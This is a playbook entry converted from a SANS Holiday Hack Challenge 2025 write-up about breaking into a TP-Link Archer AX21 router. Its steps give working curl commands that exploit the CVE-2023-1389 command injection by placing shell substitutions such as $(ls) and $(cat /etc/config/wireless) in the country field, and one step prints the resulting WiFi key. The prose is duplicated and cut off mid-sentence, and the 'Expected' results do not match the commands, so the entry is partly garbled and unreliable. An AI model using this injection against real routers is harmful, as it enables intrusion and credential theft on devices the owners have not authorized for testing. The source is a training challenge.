---
id: challenge-task-14-dosis-network-down-7e1c74
name: TASK 14 - Dosis Network Down
description: Drop by JJ's 24-7 for a network rescue and help restore the holiday cheer. What is the WiFi password found in the router's config?
category: misc
triggers: [task 14 - dosis network down, general, sans holiday hack challenge 2025, task, dosis, network, down]
tools: [curl, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: beta-j-sans-holiday-hack-challenge-2025-6a86500a3f5e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# TASK 14 - Dosis Network Down

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `beta-j-sans-holiday-hack-challenge-2025-6a86500a3f5e.json` (`TECH-930102ADEE52D8E5`)
**Source validation:** `imported`

## When to use

- TASK 14 - Dosis Network Down
- general
- SANS Holiday Hack Challenge 2025

## Steps

### 1. PROCEDURE :

At the 24-7 shop, Janusz tells us that the gnomes have somehow managed to change the wifi router's admin password and 'probably mucked up' all its settings. We are greeted by a login prompt asking us for a password. The screen tells us that the Hardware version is AX21 v2.0. If we follow the suggestion in the hint and search for "archer ax21 v2.0 uci vulnerability", the top result is a statement issued by TP-Link regarding a Remote Code execution Vulnerability CVE-2023-1389. This in turn points

```bash
└─$ curl -k -X POST "https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country" -d 'operation=write&country=$(ls)'
OK

└─$ curl -k -X POST "https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country" -d 'operation=write&country=$(ls)'

bin
cgi-bin
dev
etc
home
lib
lib64
mnt
opt
proc
root
sbin
sys
tmp
usr
var
www
```

**Expected:** └─$ curl -k -X POST "https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country" -d 'operation=write&country=TEST_STRING' {"data":{"country":"TEST_STRING"},"success":true}

### 2. PROCEDURE : (command 2)

At the 24-7 shop, Janusz tells us that the gnomes have somehow managed to change the wifi router's admin password and 'probably mucked up' all its settings. We are greeted by a login prompt asking us for a password. The screen tells us that the Hardware version is AX21 v2.0. If we follow the suggestion in the hint and search for "archer ax21 v2.0 uci vulnerability", the top result is a statement issued by TP-Link regarding a Remote Code execution Vulnerability CVE-2023-1389. This in turn points

```bash
┌──(test㉿KaliServer1)-[~]
└─$ curl -k -X POST "https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country" -d 'operation=write&country=$(cat /etc/config/wireless)'

...
...
...

config wifi-iface 'default_radio0'
        option device 'radio0'
        option network 'lan'
        option mode 'ap'
        option ssid 'DOSIS-247_2.4G'
        option encryption 'psk2'
        option key 'SprinklesAndPackets2025!'

config wifi-iface 'default_radio1'
        option device 'radio1'
        option network 'lan'
        option mode 'ap'
        option ssid 'DOSIS-247_5G'
        option encryption 'psk2'
        option key 'SprinklesAndPackets2025!'
```

**Expected:** └─$ curl -k -X POST "https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country" -d 'operation=write&country=TEST_STRING' {"data":{"country":"TEST_STRING"},"success":true}

## Placeholders to review

`POST`, `DOSIS`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
